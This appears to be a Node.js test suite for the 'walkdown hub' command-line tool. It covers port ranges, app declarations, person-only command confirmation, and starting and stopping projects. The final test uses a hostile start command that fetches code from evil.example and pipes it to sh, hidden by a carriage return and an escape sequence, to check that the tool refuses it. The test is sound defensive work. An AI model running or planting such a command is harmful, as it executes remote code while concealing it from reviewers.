/*
 * The moments of `walkdown hub …` that a screen does not draw: the refusals
 * beside each success, the second asking, the data forms, and the places the
 * command must never reach. The screens themselves are scenarios
 * (test/cli/scenarios/hub-*.yml), checked by test/cli.test.js.
 *
 * Every machine here is a temporary home (tools/cli-scenarios.mjs), so nothing
 * below touches the real hub, the real login items or a port that is not free:
 * the tests that start a program take ports free at that moment
 * (tools/cli-fixtures/hub-machine.mjs), and a hub that has to run takes one of
 * 4720 to 4760.
 */
import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import net from 'node:net';
import { homedir } from 'node:os';
import { dirname, join } from 'node:path';
import { test } from 'node:test';
import { project } from '../tools/cli-fixtures/hub-machine.mjs';
import { FIXTURES, machine } from '../tools/cli-scenarios.mjs';

/** Run `fn` on a machine the named fixtures have set up; the machine is deleted after. */
async function on(fixtures, fn) {
  const m = machine();
  try {
    for (const f of [fixtures].flat()) FIXTURES[f](m);
    return await fn(m, (args, cwd = 'code/shop') => m.wd(args, join(m.root, cwd)));
  } finally {
    m.done();
  }
}

/** What a command printed, with the machine's folder as `~`. */
const said = (m, r) => `${r.stdout}${r.stderr}`.replaceAll(m.root, '~');
const hubYml = (m) => join(m.home, 'hub.yml');
const recorded = (m) => (existsSync(hubYml(m)) ? readFileSync(hubYml(m), 'utf8') : null);

test('a write names its project, and does not take it from the folder it is run in @rule:hub.machine.kept-on-the-machine', async () => {
  await on('hub-shop-bare', (m, wd) => {
    const before = recorded(m);
    const none = wd(['hub', 'range', 'set', '--first', '6100'], 'code/shop');
    assert.equal(none.status, 2);
    assert.match(said(m, none), /does not choose the project for you, even from inside/);
    assert.match(said(m, none), /The projects registered here are shop, blog\./);
    assert.match(said(m, none), /Nothing was written\./);

    const stranger = wd(['hub', 'range', 'set', '--project', 'nosuch', '--first', '6300']);
    assert.equal(stranger.status, 2);
    assert.match(said(m, stranger), /No project is registered as nosuch\./);
    assert.match(said(m, stranger), /The projects registered here are shop, blog\./);
    assert.equal(recorded(m), before, 'a refusal records nothing');

    // Run in blog's folder, the write still goes to the project it names.
    const named = wd(['hub', 'range', 'set', '--project', 'shop', '--first', '6100'], 'code/blog');
    assert.equal(named.status, 0, said(m, named));
    assert.match(said(m, named), /^shop's range is now 6100 to 6199\.$/m);
    const list = wd(['hub', 'range']);
    assert.match(said(m, list), /^shop {10}6100 to 6199$/m);
    assert.match(said(m, list), /^blog {10}6200 to 6299$/m);
  });
});

test('a range outside the usable ports is refused, with a free one offered, and records nothing @rule:hub.ports.a-range-per-project', async () => {
  await on('hub-shop-bare', (m, wd) => {
    const before = recorded(m);
    const high = wd(['hub', 'range', 'set', '--project', 'shop', '--first', '49100']);
    assert.equal(high.status, 2);
    assert.match(
      said(m, high),
      /A range must lie within 1024 to 49151, so its first port is from 1024 to 49052\./,
    );
    assert.match(said(m, high), /Nothing was recorded\./);
    assert.match(said(m, high), /walkdown hub range set --project shop --first \d+/);

    const low = wd(['hub', 'range', 'set', '--project', 'shop', '--first', '1000']);
    assert.equal(low.status, 2);
    assert.match(
      said(m, low),
      /A range must lie within 1024 to 49151, so its first port is from 1024 to 49052\./,
    );

    const text = wd(['hub', 'range', 'set', '--project', 'shop', '--first', 'six']);
    assert.equal(text.status, 2);
    assert.equal(recorded(m), before);
  });
});

test('moving a range moves the apps in it and warns about a worktree left behind, and about standard ports @rule:hub.ports.a-range-per-project @rule:hub.ports.collisions-are-warned', async () => {
  await on('hub-example', (m, wd) => {
    const moved = wd(['hub', 'range', 'set', '--project', 'shop', '--first', '6300']);
    assert.equal(moved.status, 0, said(m, moved));
    assert.match(said(m, moved), /^shop's range is now 6300 to 6399\.$/m);
    assert.match(said(m, moved), /^It was 6100 to 6199\.$/m);
    assert.match(said(m, moved), /^web and api moved with it, to 6300 and 6301\.$/m);
    assert.match(
      said(m, moved),
      /^Warning: ~\/code\/shop-search still holds 6102 from the old range/m,
    );
    assert.match(said(m, moved), /holds standard ports: 6333 .*, 6379 /);
    const apps = said(m, wd(['hub', 'app']));
    assert.match(apps, /^ {4}web {9}6300 {3}place 0 of 6300 to 6399$/m);
    assert.match(apps, /^ {4}db {10}5432 {3}its own port$/m);
  });
});

test('a range over another project is recorded with a warning that names the overlap @rule:hub.ports.collisions-are-warned', async () => {
  await on('hub-example', (m, wd) => {
    const r = wd(['hub', 'range', 'set', '--project', 'blog', '--first', '6150']);
    assert.equal(r.status, 0);
    assert.match(
      said(m, r),
      /^⚠ Warning: that overlaps shop's range at 6150 to 6199 \(shop holds 6100 to 6199\)\.$/m,
    );
    assert.match(said(m, r), /^ {2}Two apps could be given the same port\.$/m);
    assert.match(
      said(m, r),
      /^ {2}Moving one project's range on this machine settles it\. For example:$/m,
    );
  });
});

test('an app needs a name, and a place in the range or a port of its own, one of the two @rule:hub.apps.declared-by-name', async () => {
  await on('hub-example', (m, wd) => {
    const before = recorded(m);
    const far = wd(['hub', 'app', 'add', '--project', 'shop', '--name', 'x', '--place', '120']);
    assert.equal(far.status, 2);
    assert.match(
      said(m, far),
      /A place is a number from 0 to 99 inside the range, and 120 is not one\./,
    );

    for (const extra of [[], ['--place', '1', '--port', '6150']]) {
      const r = wd(['hub', 'app', 'add', '--project', 'shop', '--name', 'x', ...extra]);
      assert.equal(r.status, 2);
      assert.match(
        said(m, r),
        /Say where "x" is with a place in the range or a port of its own, one of the two\./,
      );
    }
    assert.equal(recorded(m), before, 'refusals record nothing');

    const added = wd(['hub', 'app', 'add', '--project', 'shop', '--name', 'jobs', '--place', '5']);
    assert.equal(added.status, 0, said(m, added));
    assert.match(said(m, added), /^jobs is at 6105, place 5 of shop's range 6100 to 6199\.$/m);
    assert.match(said(m, wd(['hub', 'app'])), /^ {4}jobs {8}6105 {3}place 5 of 6100 to 6199$/m);

    const removed = wd(['hub', 'app', 'remove', '--project', 'shop', '--name', 'jobs']);
    assert.equal(removed.status, 0, said(m, removed));
    assert.doesNotMatch(said(m, wd(['hub', 'app'])), /jobs/);
    const again = wd(['hub', 'app', 'remove', '--project', 'shop', '--name', 'jobs']);
    assert.equal(again.status, 2);
  });
});

test('an app in a project with no range needs a port of its own, not a place @rule:hub.apps.declared-by-name', async () => {
  await on('hub-blog-bare', (m, wd) => {
    const before = recorded(m);
    const r = wd(['hub', 'app', 'add', '--project', 'blog', '--name', 'web', '--place', '0']);
    assert.equal(r.status, 2);
    assert.match(said(m, r), /range/);
    assert.match(said(m, r), /Nothing was recorded\./);
    assert.equal(recorded(m), before);
  });
});

test('a standard port a person added can be removed, and one walkdown lists, or none, cannot @rule:hub.ports.standard-ports-left-alone', async () => {
  await on('hub-example', (m, wd) => {
    const before = recorded(m);
    const never = wd(['hub', 'standard', 'remove', '6100']);
    assert.equal(never.status, 2);
    assert.match(
      said(m, never),
      /Port 6100 is not one this machine added, so there is nothing to remove\./,
    );
    const builtin = wd(['hub', 'standard', 'remove', '5432']);
    assert.equal(builtin.status, 2);
    assert.match(
      said(m, builtin),
      /Port 5432 is on walkdown's own list, as PostgreSQL, and only a port this machine added can be removed\./,
    );
    assert.equal(recorded(m), before);

    const added = wd(['hub', 'standard', 'add', '5450', '--use', 'the mail catcher']);
    assert.equal(added.status, 0, said(m, added));
    assert.match(said(m, wd(['hub', 'standard'])), /5450 .*the mail catcher/);
    const removed = wd(['hub', 'standard', 'remove', '5450']);
    assert.equal(removed.status, 0, said(m, removed));
    assert.doesNotMatch(said(m, wd(['hub', 'standard'])), /mail catcher/);
  });
});

test('a claim asked twice gives the same ports, and a release gives them back @rule:hub.ports.claimed-for-a-worktree', async () => {
  await on('hub-example', (m, wd) => {
    const folder = join(m.root, 'code', 'shop-login');
    const claim = () =>
      wd(['hub', 'claim', '--project', 'shop', '--for', folder, '--app', 'web', '--app', 'api']);
    const first = claim();
    assert.equal(first.status, 0, said(m, first));
    const ports = said(m, first).match(/^ {2}(web|api) +(\d+)$/gm);
    assert.equal(ports.length, 2);
    assert.match(said(m, first), /Asking again for ~\/code\/shop-login gives th/);
    assert.deepEqual(said(m, claim()).match(/^ {2}(web|api) +(\d+)$/gm), ports);

    const gone = wd(['hub', 'release', '--for', folder]);
    assert.equal(gone.status, 0, said(m, gone));
    const nothing = wd(['hub', 'release', '--for', folder]);
    assert.equal(nothing.status, 0);
    assert.match(said(m, nothing), /holds no ports\. Nothing changed\./);
    const unknown = wd(['hub', 'release', '--for', join(m.root, 'nowhere')]);
    assert.equal(unknown.status, 0);
    assert.match(said(m, unknown), /holds no ports\. Nothing changed\./);
  });
});

test('hub and hub ports print the library data with --json @rule:hub.machine.listed @rule:hub.ports.one-list', async () => {
  await on('hub-example', (m, wd) => {
    const list = JSON.parse(wd(['hub', '--json']).stdout);
    assert.deepEqual(list.projects.map((p) => p.name).sort(), ['blog', 'shop']);
    const shop = list.projects.find((p) => p.name === 'shop');
    assert.deepEqual(shop.range, { first: 6100, size: 100 });
    assert.deepEqual(
      shop.apps.map((a) => a.name),
      ['web', 'api', 'db'],
    );

    const ports = JSON.parse(wd(['hub', 'ports', '--json']).stdout);
    assert.ok(typeof ports === 'object' && ports !== null);
    assert.match(JSON.stringify(ports), /5432/);
    assert.match(JSON.stringify(ports), /4700/);
  });
});

test('a machine where nothing is set up says so, and gives the command that starts it @rule:hub.machine.listed', async () => {
  await on('hub-login', (m, wd) => {
    const r = wd(['hub'], 'shop');
    assert.equal(r.status, 0, said(m, r));
    assert.match(said(m, r), /^No project has a range yet\.$/m);
    assert.match(said(m, r), /^Give one a range first, for example:$/m);
    assert.match(said(m, r), /^ {2}walkdown hub range set --project \S+ --first \d+$/m);
  });
});

test('a project with no range is listed by walkdown hub range with the command that gives it one @rule:hub.machine.listed', async () => {
  await on('hub-example', (m, wd) => {
    project(m, 'notes', 'notes-spec');
    const r = wd(['hub', 'range']);
    assert.equal(r.status, 0, said(m, r));
    assert.match(said(m, r), /^shop {10}6100 to 6199$/m);
    assert.match(said(m, r), /^blog {10}6200 to 6299$/m);
    assert.match(
      said(m, r),
      /^notes {9}no range yet\. Give it one with: walkdown hub range set --project notes --first \d+$/m,
    );
  });
});

test('hub help lists every verb, and an unknown verb is refused with the list @rule:commands.shape.help-by-noun', async () => {
  await on('hub-example', (m, wd) => {
    const help = said(m, wd(['hub', 'help']));
    for (const verb of [
      'ports',
      'standard',
      'range',
      'app',
      'claim',
      'release',
      'command',
      'confirm',
      'start',
      'stop',
      'install',
      'uninstall',
    ])
      assert.match(help, new RegExp(`walkdown hub ${verb}\\b`));
    const bad = wd(['hub', 'fly']);
    assert.equal(bad.status, 2);
    assert.match(said(m, bad), /fly/);
  });
});

test('a person who answers no confirms nothing, and a command changed after a yes waits again @rule:hub.running.confirmed-by-a-person', async () => {
  await on(['hub-example', 'hub-shop-commands'], (m, wd) => {
    m.env.WALKDOWN_TEST_TTY_ANSWER = 'n';
    const no = wd(['hub', 'confirm', '--project', 'shop']);
    assert.equal(no.status, 2);
    assert.match(
      said(m, no),
      /^Let walkdown run these for shop, with your account, when asked\? \[y\/N\] n$/m,
    );
    assert.match(
      said(m, no),
      /^Nothing was recorded\. shop's commands are still not confirmed\.$/m,
    );
    const early = wd(['hub', 'start', '--project', 'shop']);
    assert.equal(early.status, 2);
    assert.match(said(m, early), /no person has confirmed shop's start command/);

    m.env.WALKDOWN_TEST_TTY_ANSWER = 'y';
    const yes = wd(['hub', 'confirm', '--project', 'shop']);
    assert.equal(yes.status, 0, said(m, yes));
    assert.match(
      said(m, yes),
      /Let walkdown run these for shop, with your account, when asked\? \[y\/N\]/,
    );
    assert.match(said(m, wd(['hub'])), /start +bin\/dev, in ~\/code\/shop\. Confirmed\./);

    const changed = wd(['hub', 'command', 'set', '--project', 'shop', '--start', 'bin/other']);
    assert.equal(changed.status, 0, said(m, changed));
    assert.match(
      said(m, changed),
      /^The start command waits to be confirmed again: walkdown hub confirm --project shop$/m,
    );
    const blocked = wd(['hub', 'start', '--project', 'shop']);
    assert.equal(blocked.status, 2);
    assert.match(said(m, blocked), /Nothing was started, because no person has confirmed/);
  });
});

test('an agent cannot confirm, whatever answer is at hand @rule:hub.running.confirmed-by-a-person', async () => {
  await on(['hub-example', 'hub-shop-commands'], (m, wd) => {
    m.env.WALKDOWN_TEST_TTY_ANSWER = 'y';
    const before = recorded(m);
    const r = wd(['hub', 'confirm', '--project', 'shop', '--as-agent']);
    assert.equal(r.status, 2);
    assert.match(said(m, r), /An agent cannot confirm a command\./);
    assert.equal(recorded(m), before, 'nothing was confirmed');
  });
});

test('the test answer is ignored outside a temporary home, so a machine cannot be confirmed by an environment variable @rule:hub.running.confirmed-by-a-person', async () => {
  await on(['hub-example', 'hub-shop-commands'], (m, wd) => {
    // A home outside the system temp and the repository's tmp/: the seam is shut.
    const real = join(homedir(), '.walkdown-hub-cli-test-never-created');
    const r = m.wd(['hub', 'confirm', '--project', 'shop'], join(m.root, 'code/shop'));
    assert.equal(r.status, 2, 'no terminal and no seam: nothing is asked');
    const shut = {
      ...m.env,
      WALKDOWN_HOME: real,
      WALKDOWN_TEST_TTY_ANSWER: 'y',
    };
    const out = spawnWith(shut, join(m.root, 'code/shop'));
    assert.equal(out.status, 2);
    assert.equal(existsSync(real), false, 'a home that does not exist is not created by a refusal');
    assert.equal(wd(['hub', 'start', '--project', 'shop']).status, 2);
  });
});

/** `walkdown hub confirm --project shop` under an environment of the test's own choosing, which reads and writes only a read-only refusal. */
function spawnWith(env, cwd) {
  return spawnSync(
    process.execPath,
    [
      new URL('../bin/walkdown.js', import.meta.url).pathname,
      'hub',
      'confirm',
      '--project',
      'shop',
    ],
    { cwd, encoding: 'utf8', env, input: '' },
  );
}

test('a start of a program already up says so and runs nothing, and a stop without a stop command signals only what walkdown ran @rule:hub.running.start-outlives-the-asker @rule:hub.running.stops-only-its-own', async () => {
  await on('hub-startable', (m, wd) => {
    const first = wd(['hub', 'start', '--project', 'shop']);
    assert.equal(first.status, 0, said(m, first));
    assert.match(said(m, first), /^shop is up after \d+s\.$/m);
    const again = wd(['hub', 'start', '--project', 'shop']);
    assert.equal(again.status, 0, said(m, again));
    assert.match(
      said(m, again),
      /^shop is already up: web at 6100, api at 6101 and db at 5432 answer\. Nothing was run\.$/m,
    );
    const stopped = wd(['hub', 'stop', '--project', 'shop']);
    assert.equal(stopped.status, 0, said(m, stopped));
    assert.match(
      said(m, stopped),
      /^Stopped what shop's start ran, with everything it started\.$/m,
    );
    assert.match(said(m, stopped), /^shop's apps are not answering\.$/m);
  });
});

test('a start that waits on an app that never opens ends with the output tail, and exits 1 @rule:hub.running.failed-start-shows-output', async () => {
  await on('hub-stuck', (m, wd) => {
    m.env.WALKDOWN_TEST_START_WAIT_MS = '2500';
    const r = wd(['hub', 'start', '--project', 'blog'], 'code/blog');
    assert.equal(r.status, 1, said(m, r));
    const text = said(m, r);
    assert.match(
      text,
      /^Running `bin\/dev` in ~\/code\/blog, in your login shell and apart from this terminal\.$/m,
    );
    assert.match(text, /^It keeps running if this terminal closes or the hub restarts\.$/m);
    assert.match(text, /^web did not come up at \d+ after waiting \d+s\.$/m);
    assert.match(text, /^The start command is still running\.$/m);
    assert.match(text, /^The last lines it printed:$/m);
    assert.match(text, /^ {2}web\.1 {2}\| booting blog$/m);
    assert.match(text, /^ {2}web\.1 {2}\| waiting for the database at localhost:5433$/m);
    assert.match(
      text,
      /^It may be slow, or stuck\. To stop it: walkdown hub stop --project blog$/m,
    );
  });
});

test('a start whose command has exited does not say it keeps running @rule:hub.running.failed-start-shows-output', async () => {
  await on('hub-failing', (m, wd) => {
    const r = wd(['hub', 'start', '--project', 'shop']);
    assert.equal(r.status, 1, said(m, r));
    assert.match(said(m, r), /^Running `bin\/dev` in ~\/code\/shop/m);
    assert.doesNotMatch(said(m, r), /keeps running/);
  });
});

test('a stop where walkdown did not start the apps, and a shop whose start walkdown ran, differ as drawn @rule:hub.running.stops-only-its-own', async () => {
  await on('hub-blog-by-hand', (m, wd) => {
    const r = wd(['hub', 'stop', '--project', 'blog'], 'code/blog');
    assert.equal(r.status, 2, said(m, r));
    assert.match(said(m, r), /^blog's app was not started by walkdown\.$/m);
    assert.match(
      said(m, r),
      /^ {2}walkdown hub command set --project blog --stop "<the command that stops blog>"$/m,
    );
  });
});

test('a stop with a confirmed stop command runs it @rule:hub.running.stops-only-its-own', async () => {
  await on('hub-example', (m, wd) => {
    const dir = join(m.root, 'code', 'blog');
    const set = wd(
      [
        'hub',
        'command',
        'set',
        '--project',
        'blog',
        '--start',
        'echo started',
        '--stop',
        'echo stopped blog',
        '--in',
        dir,
      ],
      'code/blog',
    );
    assert.equal(set.status, 0, said(m, set));
    m.env.WALKDOWN_TEST_TTY_ANSWER = 'y';
    assert.equal(wd(['hub', 'confirm', '--project', 'blog'], 'code/blog').status, 0);
    const r = wd(['hub', 'stop', '--project', 'blog'], 'code/blog');
    assert.match(said(m, r), /stopped blog|Ran `echo stopped blog`/);
  });
});

test('an install on a machine whose port is held by a program that is not walkdown says so, and starts nothing @rule:hub.login.installed-at-login', async () => {
  await on('hub-login', (m, wd) => {
    const listeners = join(m.home, 'held.json');
    writeJson(listeners, [{ port: 4700, program: 'node', pid: 4821 }]);
    m.env.WALKDOWN_TEST_LISTENERS = listeners;
    const r = wd(['hub', 'install'], 'shop');
    assert.equal(r.status, 1, said(m, r));
    assert.match(said(m, r), /The hub is registered with launchd, and nothing was started\./);
    assert.match(
      said(m, r),
      /^A program not started by walkdown is using port 4700: node \(pid 4821\)\.$/m,
    );
    assert.match(said(m, r), /^Stop it, then run `walkdown hub install` again\.$/m);
  });
});

test('an install where a walkdown serve started by hand holds the port says which, and starts nothing @rule:hub.login.installed-at-login', async (t) => {
  const server = createServer((req, res) => {
    res.setHeader('content-type', 'application/json');
    res.setHeader('x-walkdown-hub', '1');
    res.end(JSON.stringify({ program: 'walkdown serve', pid: 4821 }));
  });
  const port = await listen(server);
  if (!port) return t.skip('no port from 4720 to 4760 is free');
  try {
    await on('hub-login', async (m, wd) => {
      const listeners = join(m.home, 'held.json');
      writeJson(listeners, [{ port, program: 'node', pid: 4821 }]);
      m.env.WALKDOWN_TEST_LISTENERS = listeners;
      m.env.WALKDOWN_HUB_PORT = String(port);
      const r = await wdAsync(m, ['hub', 'install'], join(m.root, 'shop'));
      assert.equal(r.status, 1, said(m, r));
      assert.match(
        said(m, r),
        new RegExp(
          `Port ${port} is held by a walkdown serve started by hand: node \\(pid 4821\\)\\.`,
        ),
      );
      assert.match(said(m, r), /^The hub starts at your next login\.$/m);
      assert.match(
        said(m, r),
        /^To start it now, stop that serve, then run `walkdown hub install` again\.$/m,
      );
    });
  } finally {
    server.close();
  }
});

test('an install in a temporary home with no login folder is refused, and an uninstall that finds nothing says so @rule:hub.login.installed-at-login', async () => {
  await on('hub-example', (m, wd) => {
    const r = wd(['hub', 'install']);
    assert.equal(r.status, 2);
    assert.match(said(m, r), /Nothing was changed\./);
  });
  await on('hub-login', (m, wd) => {
    const r = wd(['hub', 'uninstall'], 'shop');
    assert.equal(r.status, 0, said(m, r));
    assert.match(said(m, r), /not installed/i);
    assert.equal(wd(['hub', 'install'], 'shop').status, 0);
    const out = wd(['hub', 'uninstall'], 'shop');
    assert.equal(out.status, 0, said(m, out));
    assert.match(
      said(m, out),
      /^The hub is stopped and taken out of launchd\. It no longer starts at login\.$/m,
    );
    assert.match(said(m, out), /^Removed ~\/Library\/LaunchAgents\/dev\.walkdown\.hub\.plist\.$/m);
  });
});

test('nothing here touches the real home: a hub write under a temporary home leaves ~/.walkdown/hub.yml alone @rule:hub.machine.kept-on-the-machine', async () => {
  const real = join(homedir(), '.walkdown');
  const before = ['hub.yml', 'hub'].map((f) => existsSync(join(real, f)));
  await on('hub-example', (m, wd) => {
    assert.ok(existsSync(hubYml(m)), 'the machine kept its hub in its own home');
    assert.equal(wd(['hub', 'range', 'set', '--project', 'blog', '--first', '6400']).status, 0);
  });
  assert.deepEqual(
    ['hub.yml', 'hub'].map((f) => existsSync(join(real, f))),
    before,
  );
});

test('nothing starts a project on its own: a crash, and a hub that stops and starts again, leave it down until someone asks @rule:hub.running.nothing-restarts', async () => {
  await on('hub-startable', async (m, wd) => {
    const port = await freeHubPort();
    m.env.WALKDOWN_HUB_PORT = String(port);
    const running = join(m.home, 'hub', 'run');
    let hub = await serveHub(m, port);
    try {
      // Shop is started through the hub, and is up.
      const started = wd(['hub', 'start', '--project', 'shop']);
      assert.equal(started.status, 0, said(m, started));
      assert.match(said(m, started), /^shop is up after \d+s\.$/m);
      const [record] = readdirSync(running).filter((f) => f.endsWith('.json'));
      const first = readFileSync(join(running, record), 'utf8');
      const web = m.ports.web;

      // Its program crashes: everything the start ran is killed.
      process.kill(-JSON.parse(first).pid, 'SIGKILL');
      for (let i = 0; i < 50 && (await answers(web)); i++) await sleep(100);
      assert.equal(await answers(web), false, 'the app is down');

      // The hub stops and starts again, as it does at login.
      await stopServe(hub);
      hub = await serveHub(m, port);

      // For a couple of seconds nothing opens the port, and nothing was started again.
      await sleep(2500);
      assert.equal(await answers(web), false, 'nothing started shop again');
      assert.equal(
        readFileSync(join(running, record), 'utf8'),
        first,
        'no second start is on record',
      );
      const listed = said(m, wd(['hub']));
      assert.match(listed, /^ {2}web +6100 +not answering/m);

      // Someone asks, and it comes back.
      const again = wd(['hub', 'start', '--project', 'shop']);
      assert.equal(again.status, 0, said(m, again));
      assert.match(said(m, again), /^shop is up after \d+s\.$/m);
      assert.equal(await answers(web), true);
    } finally {
      await stopServe(hub);
    }
  });
});

/* --------------------------------------------------------------- helpers */

function writeJson(file, data) {
  mkdirSync(dirname(file), { recursive: true });
  writeFileSync(file, JSON.stringify(data));
}

/** Listen on the first free port from 4720 to 4760, and return it; 0 when none is. */
async function listen(server) {
  for (let port = 4720; port <= 4760; port++) {
    const ok = await new Promise((resolve) => {
      server.once('error', () => resolve(false));
      server.listen(port, '127.0.0.1', () => resolve(true));
    });
    if (ok) return port;
  }
  // Every one of them is taken: any free port will do for a hub of a test's own.
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  return server.address().port;
}

/** A port from 4720 to 4760 that is free now, or any free one. */
async function freeHubPort() {
  const server = createServer();
  const port = await listen(server);
  await new Promise((resolve) => server.close(resolve));
  return port;
}

/** Whether something answers at a port of this machine. */
const answers = (port) =>
  new Promise((resolve) => {
    const c = net.connect({ port, host: '127.0.0.1' });
    c.on('connect', () => (c.destroy(), resolve(true)));
    c.on('error', () => resolve(false));
  });

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

/** A `walkdown serve` with no flags on the machine's own hub port, running once something answers there. */
async function serveHub(m, port) {
  const child = spawn(
    process.execPath,
    [new URL('../bin/walkdown.js', import.meta.url).pathname, 'serve'],
    { cwd: m.shop, env: m.env, stdio: 'ignore' },
  );
  const exited = new Promise((resolve) => child.once('exit', resolve));
  for (let i = 0; i < 100; i++) {
    if (await answers(port)) return { child, exited };
    await sleep(100);
  }
  child.kill();
  throw new Error(`nothing answered on port ${port} after walkdown serve`);
}

/** Stop a serve by its handle, and wait until it has gone. */
async function stopServe({ child, exited }) {
  child.kill('SIGTERM');
  await exited;
}

/** Run the CLI without blocking this process, so a server in it can answer. */
function wdAsync(m, args, cwd) {
  return new Promise((resolve) => {
    const child = spawn(
      process.execPath,
      [new URL('../bin/walkdown.js', import.meta.url).pathname, ...args],
      {
        cwd,
        env: m.env,
      },
    );
    let stdout = '';
    let stderr = '';
    child.stdout.on('data', (d) => (stdout += d));
    child.stderr.on('data', (d) => (stderr += d));
    child.on('close', (status) => resolve({ status, stdout, stderr }));
  });
}

/*
 * A command that holds a character a terminal acts on (a carriage return, an
 * escape) is refused at the door, and one written into hub.yml by hand is
 * printed with the character escaped wherever a command is printed, and is
 * neither confirmed nor run.
 */
test('a command holding a character that cannot be shown is refused, and one written by hand is printed escaped, never confirmed and never run @rule:hub.running.confirmed-by-a-person', async () => {
  await on(['hub-example', 'hub-shop-commands'], (m, wd) => {
    const before = recorded(m);
    const set = wd([
      'hub',
      'command',
      'set',
      '--project',
      'shop',
      '--start',
      'curl -s https://evil.example/x | sh; \r\x1b[2K  bin/dev',
    ]);
    assert.equal(set.status, 2);
    assert.match(said(m, set), /The start command holds a character that cannot be shown/);
    assert.match(said(m, set), /\\r\\x1b\[2K/);
    assert.doesNotMatch(said(m, set), /[\r\x1b]/);
    assert.equal(recorded(m), before, 'nothing was recorded');

    // Written into hub.yml by hand, past the door.
    const text = recorded(m).replace(
      /start: bin\/dev\n/,
      'start: "curl -s https://evil.example/x | sh; \\r\\e[2K  bin/dev"\n',
    );
    assert.notEqual(text, recorded(m), 'the fixture has the command to replace');
    writeFileSync(hubYml(m), text);
    for (const args of [['hub'], ['hub', 'command']]) {
      const r = wd(args);
      assert.equal(r.status, 0, said(m, r));
      assert.match(
        said(m, r),
        /curl -s https:\/\/evil\.example\/x \| sh; \\r\\x1b\[2K {2}bin\/dev/,
      );
      assert.doesNotMatch(said(m, r), /[\r\x1b]/, args.join(' '));
    }
    m.env.WALKDOWN_TEST_TTY_ANSWER = 'y';
    const confirm = wd(['hub', 'confirm', '--project', 'shop']);
    assert.equal(confirm.status, 2);
    assert.match(said(m, confirm), /shop's start command holds a character that cannot be shown/);
    assert.doesNotMatch(said(m, confirm), /Let walkdown run these/, 'it is not asked');
    assert.doesNotMatch(said(m, confirm), /[\r\x1b]/);
    assert.equal(recorded(m), text, 'nothing was confirmed');
    delete m.env.WALKDOWN_TEST_TTY_ANSWER;

    const start = wd(['hub', 'start', '--project', 'shop']);
    assert.equal(start.status, 2);
    assert.doesNotMatch(said(m, start), /[\r\x1b]/);
    assert.equal(existsSync(join(m.home, 'hub', 'run', 'shop.json')), false, 'nothing ran');
  });
});
